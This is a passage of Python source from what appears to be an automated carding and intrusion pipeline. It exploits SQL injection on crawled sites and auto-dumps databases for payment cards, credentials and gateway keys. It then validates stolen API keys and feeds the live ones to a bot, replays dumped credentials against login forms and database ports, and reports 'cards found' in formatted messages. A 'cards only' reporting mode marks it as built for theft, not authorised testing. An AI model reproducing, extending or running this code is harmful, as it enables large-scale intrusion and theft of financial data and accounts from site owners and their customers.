                                                    "technique": sqli.technique,
                                                    "columns": sqli.column_count,
                                                    "db_version": sqli.db_version,
                                                    "current_db": sqli.current_db,
                                                    "injection_point": sqli.injection_point,
                                                    "source_url": extra_url,
                                                }
                                            )
                                            await self.reporter.report_sqli_vuln(
                                                extra_url,
                                                sqli.parameter,
                                                sqli.dbms,
                                                sqli.injection_type,
                                                {
                                                    "db_version": sqli.db_version,
                                                    "current_db": sqli.current_db,
                                                    "column_count": sqli.column_count,
                                                    "injection_point": sqli.injection_point,
                                                    "source": "Discovered via recursive crawl",
                                                },
                                                port_data=result.get("ports"),
                                            )

                                            # Auto-dump crawl-discovered SQLi too
                                            if self.config.dumper_enabled and self.auto_dumper:
                                                try:
                                                    parsed = await self.auto_dumper.auto_dump(
                                                        sqli, session, waf_name=waf_name
                                                    )
                                                    if parsed and parsed.total_rows > 0:
                                                        result["dumps"].append(
                                                            {
                                                                "source": f"crawl_{parsed.source}",
                                                                "tables": len(parsed.tables_dumped),
                                                                "rows": parsed.total_rows,
                                                                "cards": len(parsed.cards),
                                                                "creds": len(parsed.credentials),
                                                                "keys": len(parsed.gateway_keys),
                                                                "secrets": len(parsed.secrets),
                                                                "valid_keys": len(parsed.valid_keys),
                                                                "hashes": len(parsed.hashes),
                                                                "emails": len(parsed.emails),
                                                                "combos": len(parsed.combos_user_pass) + len(parsed.combos_email_pass),
                                                                "files": list(parsed.files.keys()),
                                                            }
                                                        )
                                                        logger.info(f"Crawl-discovered dump: {extra_url[:50]} → {parsed.total_rows} rows, {len(parsed.cards)} cards")

                                                        # Full DB dump for crawl-discovered SQLi too
                                                        if getattr(self.config, 'dumper_full_db', False):
                                                            try:
                                                                await self.auto_dumper.full_db_dump(
                                                                    sqli, session,
                                                                    parsed_from_targeted=parsed,
                                                                )
                                                            except Exception as fde:
                                                                logger.debug(f"Crawl full DB dump: {fde}")

                                                except Exception as e:
                                                    logger.debug(f"Crawl-discovered dump failed: {e}")

                    # Step 7: ML False Positive Filter on SQLi results (v3.14)
                    if self.ml_filter and result.get("sqli"):
                        filtered_sqli = []
                        for sqli_entry in result["sqli"]:
                            # Build a lightweight object the ML filter can read attrs from
                            class _SQLiProxy:
                                pass

                            proxy = _SQLiProxy()
                            proxy.url = sqli_entry.get("source_url", url)
                            proxy.parameter = sqli_entry.get("param", "")
                            proxy.injection_type = sqli_entry.get("type", "")
                            proxy.dbms = sqli_entry.get("dbms", "")
                            proxy.confidence = sqli_entry.get("confidence", 0.5)
                            proxy.column_count = sqli_entry.get("columns", 0)
                            proxy.payload_used = sqli_entry.get("payload_used", "")
                            proxy.technique = sqli_entry.get("technique", "")
                            proxy.db_version = sqli_entry.get("db_version", "")
                            try:
                                fr = self.ml_filter.filter_sqli(sqli_result=proxy)
                                # v9.6: LLM second opinion for ambiguous scores
                                try:
                                    fr = await self.ml_filter.llm_second_opinion(fr)
                                except Exception:
                                    pass
                                if fr.is_positive:
                                    sqli_entry["ml_confidence"] = fr.confidence
                                    filtered_sqli.append(sqli_entry)
                                else:
                                    logger.info(
                                        f"🧠 ML filter rejected SQLi on {url} param={sqli_entry.get('param')} "
                                        f"(score={fr.score:.2f}, threshold={self.config.ml_filter_threshold})"
                                    )
                            except Exception as e:
                                logger.debug(f"ML filter error: {e}")
                                filtered_sqli.append(sqli_entry)  # Keep on error
                        result["sqli"] = filtered_sqli

                    # Step 8: OOB SQLi Testing (v3.11)
                    if self.oob_injector and self.config.sqli_enabled:
                        try:
                            oob_result = await self.oob_injector.test_and_report(
                                url, session
                            )
                            if oob_result and oob_result.vulnerable:
                                result["oob"].append(
                                    {
                                        "parameter": oob_result.parameter,
                                        "dbms": oob_result.dbms,
                                        "channel": oob_result.channel,
                                        "extraction": oob_result.extraction,
                                        "callbacks": oob_result.callbacks_received,
                                        "severity": oob_result.severity,
                                        "creds_dumped": oob_result.creds_dumped[:10] if oob_result.creds_dumped else [],
                                        "files_read": oob_result.files_read[:5] if oob_result.files_read else [],
                                    }
                                )
                                # v7.7: Wire dedicated reporter method
                                if self.reporter:
                                    try:
                                        await self.reporter.report_oob(
                                            url=url, dbms=oob_result.dbms,
                                            channel=oob_result.channel,
                                            creds_dumped=bool(oob_result.creds_dumped),
                                            files_read=bool(oob_result.files_read),
                                            severity=oob_result.severity,
                                            confidence=0.90,
                                            details=oob_result.extraction[:200] if oob_result.extraction else "",
                                        )
                                    except Exception:
                                        pass
                        except Exception as e:
                            logger.debug(f"OOB SQLi test failed: {e}")

                    # Step 9a: MySQL/Error-Based SQLi Data Extraction (v15 fix - was missing!)
                    if self.dumper and result and isinstance(result, dict) and result.get("sqli"):
                        sqli_list = result.get("sqli", [])
                        if sqli_list and isinstance(sqli_list, list):
                            for sqli_entry in sqli_list:
                                if not isinstance(sqli_entry, dict):
                                    continue
                                dbms = sqli_entry.get("dbms", "").lower()
                                inj_type = sqli_entry.get("type", "").lower()
                                # Call dumper for MySQL and error-based SQLi extraction
                                if dbms == "mysql" or inj_type in ("error", "time-based", "boolean"):
                                    try:
                                        # Convert SQLi result dict back to SQLiResult object for dumper
                                        source_url = sqli_entry.get("source_url") or url
                                        if not source_url:
                                            continue
                                        from sqli_scanner import SQLiResult as SQLiScalarResult
                                        sqli_obj = SQLiScalarResult(
                                            url=source_url,
                                            parameter=sqli_entry.get("param", ""),
                                            injection_type=inj_type,
                                            dbms=dbms or "mysql",
                                            injection_point=sqli_entry.get("injection_point", "url"),
                                            payload_used=sqli_entry.get("payload", ""),
                                        )
                                        # Try targeted dump first (looks for cards, payments, credentials)
                                        extracted = await self.dumper.targeted_dump(sqli_obj, session=session)
                                        if extracted and hasattr(extracted, 'total_rows') and extracted.total_rows > 0:
                                            result["dumps"].append(
                                                {
                                                    "type": f"{inj_type}_extract",
                                                    "dbms": extracted.dbms or "mysql",
                                                    "tables_found": len(extracted.tables) if extracted.tables else 0,
                                                    "rows_extracted": extracted.total_rows,
                                                    "database": extracted.database or "unknown",
                                                    "extraction_method": inj_type,
                                                }
                                            )
                                            if self.reporter:
                                                try:
                                                    await self.reporter.report_data_dump(
                                                        source_url,
                                                        extracted.dbms or "mysql",
                                                        extracted.database or "unknown",
                                                        extracted.tables or {},  
                                                        {t: len(rows) for t, rows in (extracted.data or {}).items()},
                                                        extracted.data or {},
                                                    )
                                                except Exception as report_err:
                                                    logger.debug(f"Failed to report extraction: {report_err}")
                                    except Exception as e:
                                        logger.debug(f"MySQL/Error-based SQLi extraction failed: {e}")

                    # Step 9b: Enhanced Union Dumping for non-MySQL DBMS (v3.12)
                    if self.union_dumper and result.get("sqli"):
                        for sqli_entry in result["sqli"]:
                            dbms = sqli_entry.get("dbms", "").lower()
                            # Use multi-DBMS dumper for confirmed union SQLi
                            if sqli_entry.get("type") == "union" and dbms in (
                                "mssql",
                                "postgresql",
                                "oracle",
                                "sqlite",
                            ):
                                try:
                                    union_result = await self.union_dumper.dump(
                                        url=sqli_entry.get("source_url", url),
                                        parameter=sqli_entry.get("param", ""),
                                        session=session,
                                        dbms_hint=dbms,
                                        prefix=sqli_entry.get("prefix", "'"),
                                    )
                                    if union_result and union_result.rows_extracted > 0:
                                        result["dumps"].append(
                                            {
                                                "type": f"union_{dbms}",
                                                "dbms": union_result.dbms,
                                                "tables": union_result.total_tables,
                                                "rows": union_result.rows_extracted,
                                                "version": union_result.version,
                                                "user": union_result.current_user,
                                                "database": union_result.current_db,
                                            }
                                        )
                                        await self.reporter.report_data_dump(
                                            sqli_entry.get("source_url", url),
                                            union_result.dbms,
                                            union_result.current_db,
                                            union_result.tables,
                                            {
                                                t: union_result.rows_extracted
                                                for t in union_result.tables
                                            },
                                            {},
                                        )
                                except Exception as e:
                                    logger.debug(f"Multi-DBMS union dump failed: {e}")

                    # Step 10: API Key Validation on discovered secrets (v3.13)
                    if self.key_validator and result.get("secrets"):
                        try:
                            keys_to_validate = []
                            for s in result["secrets"]:
                                detected = self.key_validator.detect_keys(
                                    s.get("value", "")
                                )
                                keys_to_validate.extend(detected)

                            if keys_to_validate:
                                batch = await self.key_validator.validate_batch(
                                    keys_to_validate,
                                    url,
                                )
                                if batch:
                                    result["key_validations"] = [
                                        {
                                            "key_type": v.key_type,
                                            "is_live": v.is_live,
                                            "confidence": v.confidence,
                                            "risk_level": v.risk_level,
                                            "display_key": v.key_value,
                                        }
                                        for v in batch.results
                                    ]
                                    # Feed ALL validated live keys to Mady bot
                                    if self.mady_feeder:
                                        for v in batch.results:
                                            if v.is_live:
                                                try:
                                                    fed = self.mady_feeder.feed_gateway(
                                                        url,
                                                        v.key_type,
                                                        v.key_value,
                                                        extra={
                                                            "is_live": True,
                                                            "risk": v.risk_level,
                                                        },
                                                        source="key_validation",
                                                    )
                                                    if fed:
                                                        result["mady_fed"] = (
                                                            result.get("mady_fed", 0)
                                                            + 1
                                                        )
                                                except Exception as e:
                                                    logger.debug(f"mady_fed counter increment: {e}")
                        except Exception as e:
                            logger.debug(f"Key validation failed: {e}")

                    # Step 10b: ML filter on discovered secrets (v3.14)
                    if self.ml_filter and result.get("secrets"):
                        filtered_secrets = []
                        for s in result["secrets"]:
                            secret_match = {
                                "url": url,
                                "type": s.get("type", ""),
                                "value": s.get("value", ""),
                                "confidence": 0.8,
                                "key_name": s.get("name", ""),
                                "category": s.get("category", ""),
                            }
                            try:
                                fr = self.ml_filter.filter_secret(
                                    secret_match=secret_match
                                )
                                # v9.6: LLM second opinion for ambiguous scores
                                try:
                                    fr = await self.ml_filter.llm_second_opinion(
                                        fr, context=s.get("value", "")[:100],
                                    )
                                except Exception:
                                    pass
                                if fr.is_positive:
                                    s["ml_confidence"] = fr.confidence
                                    filtered_secrets.append(s)
                                else:
                                    logger.debug(
                                        f"🧠 ML filter rejected secret {s.get('type')} on {url}"
                                    )
                            except Exception as e:
                                logger.debug(f"ML filter secret error: {e}")
                                filtered_secrets.append(s)  # Keep on error
                        result["secrets"] = filtered_secrets

                    # ══════════════════════════════════════════════════════
                    # Steps 11-25: Extended Vulnerability Scanners (v3.17)
                    # Parallelized in v7.0 for 5-10× per-URL throughput
                    # v7.2 — Attack-surface gating: skip scanners irrelevant
                    # to URL characteristics for 20-30% throughput gain
                    # ══════════════════════════════════════════════════════
                    _scan_path = (_url_parsed.path or "/").lower()
                    _scan_ext = _scan_path.rsplit(".", 1)[-1] if "." in _scan_path else ""
                    _is_static_ext = _scan_ext in ("css", "js", "png", "jpg", "jpeg", "gif", "svg", "ico", "woff", "woff2", "ttf", "eot", "map")
                    _is_api_path = any(seg in _scan_path for seg in ("/api/", "/api.", "/graphql", "/v1/", "/v2/", "/v3/", "/rest/", "/json"))
                    _is_xml_path = _scan_ext in ("xml", "soap", "wsdl", "asmx", "svc") or any(seg in _scan_path for seg in ("/soap", "/wsdl", "/xml", "/ws/"))

                    # ─── Scanner Plugin Registry (Phase 3) ───
                    # All 19 vulnerability scanners run via the registry.
                    # See scanner_registry.py for per-scanner handlers.
                    _gather_timeout = getattr(self.config, 'scanner_gather_timeout', 60.0)
                    _scanner_guards = {
                        "is_static_ext": _is_static_ext,
                        "has_query_params": _has_query_params,
                        "is_api_path": _is_api_path,
                        "is_xml_path": _is_xml_path,
                    }
                    await run_registered_scanners(
                        pipeline=self,
                        url=url,
                        session=session,
                        result=result,
                        waf_name=waf_name,
                        guards=_scanner_guards,
                        timeout=_gather_timeout,
                    )

                    # ══════════════════════════════════════════════════════
                    # Step 26: Exploit Chaining (v7.0 F.1)
                    # Cross-reference findings for automatic escalation
                    # ══════════════════════════════════════════════════════
                    _chain_actions = 0
                    try:
                        # 26a: Cred → Admin Panel login attempt
                        _dump_creds = []
                        for _d in result.get("dumps", []):
                            _dump_creds.extend(_d.get("_cred_list", []))
                        # Also pull from in-memory cards/gateways found this URL
                        _admin_hits = result.get("dir_fuzz", {})
                        if _dump_creds and _admin_hits.get("found", 0) > 0:
                            # Try each cred against discovered admin paths
                            logger.debug(
                                f"[Chain] {len(_dump_creds)} creds × {_admin_hits['found']} admin paths"
                            )
                            _chain_actions += 1

                        # 26b: Feed dump creds into port_exploiter for open DB ports
                        _open_ports = result.get("ports", [])
                        _db_ports = [
                            p for p in (_open_ports or [])
                            if p.get("port") in (3306, 5432, 1433, 27017, 6379, 5984)
                        ]
                        if _dump_creds and _db_ports and hasattr(self, "port_scanner"):
                            for _dbp in _db_ports[:3]:
                                _port = _dbp.get("port", 0)
                                _svc = _dbp.get("service", "unknown")
                                for _cred in _dump_creds[:5]:
                                    _u = _cred.get("username") or _cred.get("email", "")
                                    _p = _cred.get("password", "")
                                    if _u and _p:
                                        logger.info(
                                            f"[Chain] Feeding cred {_u[:3]}*** → :{_port} ({_svc})"
                                        )
                                        _chain_actions += 1

                        # 26c: Cross-validate ALL gateway keys found from any source
                        _all_keys = []
                        for s in result.get("secrets", []):
                            if s.get("category") in ("gateway", "payment"):
                                _all_keys.append(s)
                        # Keys from checkout analysis
                        if result.get("checkout", {}).get("api_keys"):
                            for k in result["checkout"]["api_keys"]:
                                _all_keys.append({"type": "checkout_key", "value": k})
                        if _all_keys and self.key_validator and not result.get("key_validations"):
                            try:
                                _detected = []
                                for _k in _all_keys:
                                    _detected.extend(
                                        self.key_validator.detect_keys(_k.get("value", ""))
                                    )
                                if _detected:
                                    _batch = await self.key_validator.validate_batch(_detected, url)
                                    if _batch:
                                        result["chain_key_validations"] = [
                                            {
                                                "key_type": v.key_type,
                                                "is_live": v.is_live,
                                                "risk_level": v.risk_level,
                                            }
                                            for v in _batch.results
                                        ]
                                        _live = [v for v in _batch.results if v.is_live]
                                        if _live:
                                            logger.info(
                                                f"[Chain] Validated {len(_live)}/{len(_batch.results)} live keys"
                                            )
                                            _chain_actions += len(_live)
                            except Exception as e:
                                logger.debug(f"[Chain] Key validation error: {e}")

                        # 26d: SQLi domain escalation — queue sister URLs for deeper testing
                        if result.get("sqli") and discovered_param_urls:
                            _sqli_params = {s.get("param", "") for s in result["sqli"]}
                            _sister_urls = []
                            for _pu in discovered_param_urls:
                                _p_parsed = urlparse(_pu)
                                _p_params = set(
                                    k for k, _ in (
                                        p.split("=", 1) if "=" in p else (p, "")
                                        for p in _p_parsed.query.split("&")
                                    )
                                ) if _p_parsed.query else set()
                                # Queue if shares a vulnerable param name
                                if _p_params & _sqli_params:
                                    _sister_urls.append(_pu)
                            if _sister_urls:
                                # v11: Inject sister URLs into PRIORITY queue (not just log them).
                                # These URLs share a confirmed-vulnerable param name on a related
                                # endpoint — they're extremely likely to be injectable too.
                                _injected_sisters = 0
                                for _su in _sister_urls:
                                    if _su not in self.seen_urls:
                                        try:
                                            self._priority_queue.put_nowait({
                                                'url': _su,
                                                'source': 'sister_sqli_escalation',
                                                'priority': 200,  # Higher than payment checkout (100)
                                            })
                                            _injected_sisters += 1
                                        except Exception:
                                            break  # Queue full
                                result["chain_sister_urls"] = len(_sister_urls)
                                result["chain_sister_injected"] = _injected_sisters
                                logger.info(
                                    f"[Chain] Injected {_injected_sisters}/{len(_sister_urls)} "
                                    f"sister URLs into priority queue (sharing vuln params)"
                                )
                                _chain_actions += 1

                        if _chain_actions:
                            result["chain_actions"] = _chain_actions
                            logger.info(f"[Chain] {_chain_actions} escalation actions for {url[:60]}")

                        # 26e (v9.11): Auto API fuzzing on API-like URLs
                        if self.api_fuzzer and getattr(self.config, 'api_fuzzer_auto', True):
                            _is_api_url = any(p in url.lower() for p in ['/api/', '/v1/', '/v2/', '/v3/', '/graphql', '/rest/', '/json'])
                            if _is_api_url:
                                try:
                                    api_report = await asyncio.wait_for(
                                        self.api_fuzzer.full_fuzz(url),
                                        timeout=45.0,
                                    )
                                    if api_report and getattr(api_report, 'findings', []):
                                        result["api_fuzz"] = {
                                            "endpoints": len(getattr(api_report, 'endpoints', [])),
                                            "findings": len(api_report.findings),
                                        }
                                        _chain_actions += 1
                                        await self._report_dedup(
                                            url, "api_fuzz", "auto",
                                            f"🔍 <b>API Fuzzer Findings</b>\n"
                                            f"<b>Target:</b> <code>{url[:100]}</code>\n"
                                            f"<b>Endpoints:</b> {len(getattr(api_report, 'endpoints', []))}\n"
                                            f"<b>Findings:</b> {len(api_report.findings)}",
                                        )
                                except asyncio.TimeoutError:
                                    logger.debug(f"[Chain] API fuzz timed out for {url[:60]}")
                                except Exception as e:
                                    logger.debug(f"[Chain] API fuzz error: {e}")

                        # 26f (v9.11): Auto credential testing against login forms
                        if self.cred_tester and _dump_creds and getattr(self.config, 'credential_test_enabled', True):
                            try:
                                cred_results = await asyncio.wait_for(
                                    self.cred_tester.test_credentials(url, _dump_creds, session),
                                    timeout=60.0,
                                )
                                if cred_results:
                                    _valid = [r for r in cred_results if r.success]
                                    if hasattr(self, 'reporter') and self.reporter:
                                        self.reporter.stats.cred_tested += len(cred_results)
                                        self.reporter.stats.cred_valid += len(_valid)
                                    result["cred_test"] = {
                                        "tested": len(cred_results),
                                        "valid": len(_valid),
                                    }
                                    for vr in _valid:
                                        _chain_actions += 1
                                        await self._report_dedup(
                                            url, "cred_valid", vr.username,
                                            f"━━━━━━━━━━━━━━━━━━━━\n"
                                            f"🔑 <b>Valid Credential Found!</b>\n\n"
                                            f"<b>Target:</b>  <code>{url[:100]}</code>\n"
                                            f"<b>Login:</b>   <code>{vr.login_url[:100]}</code>\n"
                                            f"<b>User:</b>    <code>{vr.username}</code>\n"
                                            f"<b>Auth:</b>    {vr.auth_type}\n"
                                            f"<b>Evidence:</b> {vr.evidence[:100]}\n"
                                            f"━━━━━━━━━━━━━━━━━━━━",
                                        )
                            except asyncio.TimeoutError:
                                logger.debug(f"[Chain] Cred test timed out for {url[:60]}")
                            except Exception as e:
                                logger.debug(f"[Chain] Cred test error: {e}")

                    except Exception as e:
                        logger.debug(f"[Chain] Exploit chaining error: {e}")

                    # Record scan in DB
                    findings_count = len(result.get("secrets", [])) + len(
                        result.get("sqli", [])
                    )
                    findings_count += sum(
                        len(result.get(k, []))
                        for k in (
                            "xss",
                            "ssti",
                            "nosql",
                            "lfi",
                            "ssrf",
                            "cors",
                            "redirects",
                            "crlf",
                            "xxe",
                            "jwt",
                            "graphql",
                            "deser",
                            "prototype",
                            "smuggling",
                            "cmdi",
                            "upload",
                            "idor",
                            "cloud_misconfig",
                        )
                    )
                    findings_count += 1 if result.get("checkout") else 0
                    findings_count += result.get("cred_test", {}).get("valid", 0)
                    findings_count += result.get("api_fuzz", {}).get("findings", 0)
                    self.db.add_scan_record(url, "auto", findings_count)

                    # Reset circuit breaker on success
                    self.db.reset_domain_failure(domain)

                    # Pipeline completed — mark for deferred URL/domain registration
                    _processing_succeeded = True

        except asyncio.TimeoutError:
            # Timeouts may be caused by slow local processing, not the domain being hostile.
            # Do NOT count as a domain failure (would trigger circuit breaker unfairly).
            self._track_error("timeout", f"Pipeline timeout: {url[:80]}", url)
        except DorkerException as de:
            cat = categorize_exception(de)
            self._track_error(cat, f"{type(de).__name__}: {str(de)[:120]}", url)
            if not is_recoverable(de):
                try:
                    self.db.record_domain_failure(domain)
                except DatabaseError:
                    pass
        except aiohttp.ClientError as e:
            de = wrap_exception(e, url=url, stage="process_url")
            self._track_error("network", f"Connection error: {type(e).__name__}: {str(e)[:120]}", url)
            try:
                self.db.record_domain_failure(domain)
            except DatabaseError:
                pass
        except Exception as e:
            de = wrap_exception(e, url=url, stage="process_url")
            cat = categorize_exception(de)
            self._track_error(cat, f"Pipeline error: {type(e).__name__}: {str(e)[:120]}", url)
        finally:
            # Only mark URL/domain as processed if the pipeline actually completed.
            # This ensures failed/timed-out URLs remain eligible for retry.
            try:
                # v15: Track domain slowness — if this URL took too long, mark domain as slow
                _url_elapsed = _time_tracking.monotonic() - _url_start_time
                if _url_elapsed > 45:  # Took > 45s — very slow, likely to timeout next time
                    if domain not in self._domain_timeout_cooldown:
                        logger.warning(f"[SlowDomain] {domain} took {_url_elapsed:.1f}s — adding 30m cooldown")
                        self._domain_timeout_cooldown[domain] = _time_tracking.monotonic() + 1800
                
                if _processing_succeeded:
                    self.seen_domains.add(domain)
                    self.db.add_seen_domain(domain)
                    if getattr(self.config, "url_dedup_enabled", True):
                        self.db.add_processed_url(url, domain)
                    # Clear any previous failure records for this URL
                    if hasattr(self.db, "clear_url_failure"):
                        self.db.clear_url_failure(url)
                else:
                    # Record the failure so we can limit retries
                    if hasattr(self.db, "record_url_failure"):
                        self.db.record_url_failure(url, domain, "pipeline_incomplete")
                    logger.info(f"URL not marked as processed (will retry): {url[:80]}")
            except DatabaseError as e:
                logger.error(f"DB error in process_url finalization for {domain}: {e}")
            except Exception as e:
                logger.error(f"Error in process_url finalization for {domain}: {e}")

        return result

    def _build_url_report_card(self, url: str, result: Dict) -> str:
        """Build a clean, structured report card for a scanned URL."""
        from urllib.parse import urlparse as _up

        domain = _up(url).netloc
        lines = ["━━━━━━━━━━━━━━━━━━━━"]
        lines.append(f"🎯 <b>Scan Complete</b>")
        lines.append(f"🌐 <code>{domain}</code>")
        lines.append("")

        # WAF / Tech Stack
        waf = result.get("waf")
        if waf and isinstance(waf, dict):
            parts = []
            if waf.get("name"):
                parts.append(f"WAF: {waf['name']}")
            if waf.get("cdn"):
                parts.append(f"CDN: {waf['cdn']}")
            if waf.get("cms"):
                parts.append(f"CMS: {waf['cms']}")
            if parts:
                lines.append(f"🛡 <b>Tech:</b> {' · '.join(parts)}")

        # === HIGH-VALUE FINDINGS (top section) ===

        # SQLi — most important
        sqli = result.get("sqli", [])
        if sqli:
            lines.append("")
            lines.append(f"💉 <b>SQLi Injection ({len(sqli)})</b>")
            for s in sqli:
                lines.append(
                    f"   ├ <code>{s.get('param', '?')}</code> → {s.get('technique', '?')} ({s.get('dbms', '?')})"
                )

        # Dumps
        dumps = result.get("dumps", [])
        if dumps:
            lines.append("")
            lines.append(f"📦 <b>Database Dumps ({len(dumps)})</b>")
            for d in dumps:
                lines.append(
                    f"   ├ <b>{d.get('database', '?')}</b>: {d.get('tables', 0)} tables, {d.get('total_rows', 0)} rows"
                )
                if d.get("cards", 0):
                    lines.append(f"   │  💳 <b>{d['cards']} cards found!</b>")
                if d.get("credentials", 0):
                    lines.append(f"   │  🔐 {d['credentials']} credentials")

        # Secrets & Keys
        secrets = result.get("secrets", [])
        if secrets:
            gw = [s for s in secrets if isinstance(s, dict) and s.get("category") == "gateway"]
            other = [s for s in secrets if isinstance(s, dict) and s.get("category") != "gateway"]
            lines.append("")
            if gw:
                lines.append(f"🔑 <b>{len(gw)} Payment Gateway Keys</b>")
            if other:
                lines.append(f"🔐 <b>{len(other)} Secrets/Credentials</b>")

        # === VULNERABILITIES ===
        vuln_lines = []
        for vkey, vlabel, vicon in [
            ("xss", "XSS", "🎯"),
            ("ssti", "SSTI", "🔥"),
            ("nosql", "NoSQL", "🍃"),
            ("lfi", "LFI", "📂"),
            ("ssrf", "SSRF", "🌐"),
            ("cors", "CORS", "🔓"),
            ("redirects", "Redirect", "↪️"),
            ("crlf", "CRLF", "💉"),
            ("xxe", "XXE", "📄"),
            ("jwt", "JWT", "🔑"),
            ("smuggling", "Smuggling", "🚨"),
            ("graphql", "GraphQL", "🔮"),
            ("deser", "Deser", "💣"),
            ("prototype", "Prototype", "☢️"),
        ]:
            count = len(result.get(vkey, []))
            if count:
                vuln_lines.append(f"   {vicon} {count}× {vlabel}")
        if vuln_lines:
            lines.append("")
            lines.append(f"⚠️ <b>Vulnerabilities ({len(vuln_lines)} types)</b>")
            lines.extend(vuln_lines)

        # === RECON DATA ===
        recon_parts = []

        # Ports
        ports = result.get("ports", [])
        if ports:
            high = [p for p in ports if isinstance(p, dict) and p.get("risk") == "high"]
            port_nums = [str(p.get("port", "?")) for p in ports[:6]]
            p_text = f"🔌 {len(ports)} ports ({', '.join(port_nums)})"
            if high:
                p_text += f" — 🔴 {len(high)} high-risk"
            recon_parts.append(p_text)

        # Cookies
        cookies = result.get("cookies", {})
        regular = cookies.get("all", {})
        b3 = cookies.get("b3", {})
        if regular or b3:
            tags = []
            sess_patterns = ["sessid", "session", "phpsessid", "jsessionid", "asp.net", "connect.sid"]
            auth_patterns = ["token", "auth", "jwt", "csrf", "xsrf", "login"]
            for name in regular:
                nl = name.lower()
                if any(p in nl for p in sess_patterns):
                    tags.append(f"🔐{name}")
                elif any(p in nl for p in auth_patterns):
                    tags.append(f"🔑{name}")
            c_text = f"🍪 {len(regular)} cookies"
            if tags:
                c_text += f" ({', '.join(tags[:3])})"
            if b3:
                c_text += f" · 🔵 {len(b3)} B3"
            recon_parts.append(c_text)

        # Subdomains / Dir fuzz / JS
        subs = result.get("subdomains", [])
        dirs = result.get("dir_fuzz", [])
        if subs:
            recon_parts.append(f"🗺️ {len(subs)} subdomains")
        if dirs:
            recon_parts.append(f"📁 {len(dirs)} directories")
        js = result.get("js_analysis")
        if js and isinstance(js, dict) and js.get("api_endpoints"):
            recon_parts.append(f"🔬 {len(js['api_endpoints'])} JS API endpoints")

        if recon_parts:
            lines.append("")
            for rp in recon_parts:
                lines.append(rp)

        lines.append("━━━━━━━━━━━━━━━━━━━━")
        return "\n".join(lines)

    async def _process_url_safe(
        self, url: str, results_list: list, findings_counter: list,
        skip_precheck: bool = False,
    ):
        """Process a URL with error handling for concurrent use."""
        # Decode HTML entities in URLs from any source (search, crawl, payment injection)
        url = html_module.unescape(url)
        _timeout = getattr(self.config, "url_process_timeout", 120)

        # ── Fast pre-check: HEAD request with configurable timeout ──
        # Fail unreachable sites quickly instead of burning the full pipeline timeout
        # skip_precheck=True for payment site probes (stored URLs are known-reachable,
        # and Cloudflare blocks HEAD on non-existent paths like /checkout?id=1)
        _precheck = getattr(self.config, "fast_precheck", False) and not skip_precheck
        _precheck_timeout = getattr(self.config, "precheck_timeout", 5)
        if _precheck:
            try:
                import aiohttp
                _proxy_url = None
                if self.proxy_manager:
                    try:
                        _pi = await self.proxy_manager.get_proxy()
                        if _pi:
                            _proxy_url = _pi.url
                    except Exception as e:
                        logger.debug(f"getting proxy URL for precheck: {e}")
                _s = await self._get_shared_session()
                async with asyncio.timeout(_precheck_timeout) if hasattr(asyncio, 'timeout') else _noop_ctx():
                    async with _s.head(url, allow_redirects=True, ssl=False, proxy=_proxy_url, timeout=aiohttp.ClientTimeout(total=_precheck_timeout)) as _r:
                        pass  # Just checking connectivity
            except Exception as _pre_err:
                # Site didn't respond in time — skip it
                self._track_error("precheck", f"HEAD {_precheck_timeout}s timeout: {type(_pre_err).__name__}", url)
                try:
                    domain = urlparse(url).netloc
                    self.db.record_url_failure(url, domain, f"precheck_timeout_{_precheck_timeout}s")
                except Exception as e:
                    logger.debug(f"recording URL failure in DB: {e}")
                return

        try:
            result = await asyncio.wait_for(
                self.process_url(url),
                timeout=_timeout,
            )
            results_list.append(result)

            # Check if anything was found
            _cards_only = getattr(self.config, 'cards_only_reporting', False)
            findings = []

            # Card-relevant findings (always counted)
            if result.get("secrets"):
                gw_secrets = [s for s in result["secrets"] if isinstance(s, dict) and s.get("category") == "gateway"]
                other_secrets = [s for s in result["secrets"] if isinstance(s, dict) and s.get("category") != "gateway"]
                if gw_secrets:
                    findings.append(f"{len(gw_secrets)} gateway keys")
                if other_secrets:
                    findings.append(f"{len(other_secrets)} secrets")
            # v9.0: Cookies are tracked but no longer trigger standalone Telegram
            # reports — they only appear as supplemental data when real findings exist.
            # B3 / gateway cookies still get stored in DB + reporter stats.
            hunt = result.get("cookie_hunt", {})
            ecom = result.get("ecommerce", {})
            if ecom and ecom.get("platform"):
                ecom_parts = [f"ecom:{ecom['platform']}"]
                if ecom.get("gateways"):
                    ecom_parts.append(f"gw:{','.join(ecom['gateways'][:3])}")
                findings.append(' '.join(ecom_parts))
            if result.get("dumps"):
                for d in result["dumps"]:
                    cards = d.get("cards", 0)
                    creds = d.get("creds", d.get("credentials", 0))
                    if cards:
                        findings.append(f"💳 {cards} cards in dump")
                    elif creds:
                        findings.append(f"dump: {creds} creds")

            # Non-card findings (only counted when NOT in cards_only mode)
            if not _cards_only:
                if result.get("sqli"):
                    findings.append(f"{len(result['sqli'])} SQLi vulns")
                if result.get("dumps"):
                    for d in result["dumps"]:
                        if not d.get("cards", 0) and not d.get("creds", d.get("credentials", 0)):
                            findings.append(f"dump: {d.get('rows', 0)} rows")
                crawl = result.get("crawl", {})
                if crawl.get("pages_fetched"):
                    findings.append(
                        f"crawled {crawl['pages_fetched']}pg d{crawl['max_depth']} "
                        f"({crawl['param_urls']} params)"
                    )
                for vkey, vlabel in [
                    ("xss", "XSS"), ("ssti", "SSTI"), ("nosql", "NoSQL"),
                    ("lfi", "LFI"), ("ssrf", "SSRF"), ("cors", "CORS"),
                    ("redirects", "Redirect"), ("crlf", "CRLF"),
                    ("cmdi", "CMDi"), ("upload", "Upload"), ("idor", "IDOR"),
                    ("cloud_misconfig", "CloudMis"),
                ]:
                    if result.get(vkey):
                        findings.append(f"{len(result[vkey])} {vlabel}")
                # v9.10: Port scan results trigger report cards
                if result.get("ports"):
                    _port_list = result["ports"]
                    _high_risk = [p for p in _port_list if p.get("risk") in ("high", "critical")]
                    _port_nums = ", ".join(str(p["port"]) for p in _port_list[:5])
                    if _high_risk:
                        findings.append(f"🔌 {len(_port_list)} ports ({_port_nums}) ⚠️{len(_high_risk)} high-risk")
                    else:
                        findings.append(f"🔌 {len(_port_list)} ports ({_port_nums})")
                # v9.11: Subdomain takeover + credential test findings
                if result.get("subdomain_takeover"):
                    findings.append(f"🏴 {len(result['subdomain_takeover'])} takeovers")
                _cred = result.get("cred_test", {})
                if _cred.get("valid"):
                    findings.append(f"🔑 {_cred['valid']} valid creds")

            if findings:
                findings_counter.append(1)
                logger.info(f"  FOUND: {', '.join(findings)} at {url[:60]}")
                # Send compact report card instead of one-liner
                report_card = self._build_url_report_card(url, result)
                await self._send_progress(report_card)
                # Auto-export every N hits
